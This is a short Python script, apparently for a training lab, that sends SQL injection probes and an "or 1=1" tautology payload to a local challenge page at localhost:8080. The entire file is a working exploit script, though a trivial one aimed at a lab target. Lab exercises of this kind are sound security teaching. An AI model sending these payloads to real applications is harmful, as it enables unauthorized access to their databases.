#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the SQL injection exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from urllib.request import urlopen
from urllib.parse import quote
urlopen("http://localhost:8080/challenge7", data=b'name=alice').read()
urlopen("http://localhost:8080/challenge7", data=b'name=' + quote("'").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("'").encode()).read()
urlopen("http://localhost:8080/challenge7", data=b'name=alice' + quote("alice' or 1=1 ; --").encode()).read()
